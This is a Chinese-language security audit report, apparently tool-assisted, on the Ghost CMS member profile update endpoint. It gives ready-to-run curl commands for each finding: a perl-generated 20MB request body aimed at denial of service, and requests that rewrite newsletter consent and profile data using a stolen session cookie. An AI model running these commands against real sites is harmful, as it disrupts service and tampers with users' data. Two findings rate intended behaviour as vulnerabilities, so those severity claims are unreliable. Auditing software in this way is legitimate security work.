# 接口审计报告

## 1. 审计入口
- 审计函数：`middleware.updateMemberData`
- 路由/URL：`PUT /members/api/member`
- 文件位置：
  - [ghost/core/core/server/web/members/app.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/members/app.js):57
  - [ghost/core/core/server/services/members/middleware.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/members/middleware.js):300
- 认证要求：成员 session

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求体 | `name` | JSON body | string | 是 | 可修改资料 |
| 请求体 | `expertise` | JSON body | string | 是 | 可修改资料 |
| 请求体 | `subscribed` | JSON body | bool | 是 | 可修改订阅状态 |
| 请求体 | `newsletters` | JSON body | array | 是 | 可修改 newsletter 选择 |
| 请求体 | `enable_comment_notifications` | JSON body | bool | 是 | 可修改评论通知 |
| 成员 session | cookie | request cookies | cookie | 是 | 决定写入对象 |

## 3. 数据流分析

1. 路由使用 `bodyParser.json({limit:'50mb'})`。
2. `updateMemberData()` 从 session 读取当前 member。
3. 仅从 body 中 `pick` 出 `name`, `expertise`, `subscribed`, `newsletters`, `enable_comment_notifications`。
4. 调用 `membersService.api.members.update(data, {id: member.id})` 写回数据库。
5. 更新完成后再次从 session 获取 member，并返回 `formattedMemberResponse(updatedMember)`。

## 4. 漏洞列表

### 漏洞 1: 50MB body 对轻量 profile 更新接口明显过大，存在可认证 DoS 面
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  该接口只需要少量字段，但接受 `50mb` JSON body。攻击者只要拥有任意成员 session，就能构造超大 body 反复打满应用层 JSON 解析和内存。
- 漏洞触发数据流：
  大 body -> `bodyParser.json({limit:'50mb'})` -> `updateMemberData()`。
- 漏洞触发 URL 参数构造：
  ```http
  PUT /members/api/member HTTP/1.1
  Content-Type: application/json

  {"name":"a","padding":"AAAA....(tens of MB)"}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  perl -e 'print "{\"name\":\"x\",\"padding\":\"" . ("A"x20000000) . "\"}"' | \
  curl -s -X PUT 'https://target/members/api/member' \
    -H 'Content-Type: application/json' \
    -H 'Cookie: ghost-members-ssr=SESSION_COOKIE' \
    --data-binary @-
  ```
- 影响：
  放大 members 应用层内存和 CPU 压力。

### 漏洞 2: 同一接口同时允许修改 `subscribed` 与 `newsletters`，一旦 session 被盗可直接篡改营销偏好
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  接口把 profile 修改和订阅偏好修改放在同一写面中。任何窃取到成员 session 的攻击者都可以静默修改 newsletter 订阅状态和评论通知设置。
- 漏洞触发数据流：
  session cookie -> `updateMemberData()` -> `members.update({subscribed, newsletters, ...})`。
- 漏洞触发 URL 参数构造：
  ```http
  PUT /members/api/member
  {"subscribed":true,"newsletters":[{"id":"1"}],"enable_comment_notifications":true}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X PUT 'https://target/members/api/member' \
    -H 'Content-Type: application/json' \
    -H 'Cookie: ghost-members-ssr=SESSION_COOKIE' \
    --data '{"subscribed":true,"enable_comment_notifications":true}'
  ```
- 影响：
  会直接改变营销同意状态和通知偏好，带来隐私、合规和垃圾通知风险。

### 漏洞 3: 写后立即返回完整 member profile，会放大成功利用后的数据回显面
- 结论：存在
- 漏洞等级：低
- 漏洞原理：
  成功写入后接口会返回完整 member 数据，而不是最小确认结果。这使得攻击者在一次成功请求中同时完成修改和数据读取。
- 漏洞触发数据流：
  update -> reload session member -> `formattedMemberResponse(updatedMember)`。
- 漏洞触发 URL 参数构造：
  ```http
  PUT /members/api/member
  {"name":"owned"}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X PUT 'https://target/members/api/member' \
    -H 'Content-Type: application/json' \
    -H 'Cookie: ghost-members-ssr=SESSION_COOKIE' \
    --data '{"name":"owned"}'
  ```

## 5. 待验证点
- 需要确认 `members.update()` 对 `newsletters` 的内部校验是否会过滤无效 ID。
- 需要查看该路由是否被前端 CSRF 之外的同站脚本广泛调用。

## 6. 结论
`PUT /members/api/member` 是一个典型的成员自助写面。当前最明显的问题是 50MB body 带来的 DoS 成本，以及 profile 与营销偏好被耦合到同一个 session 写接口中。
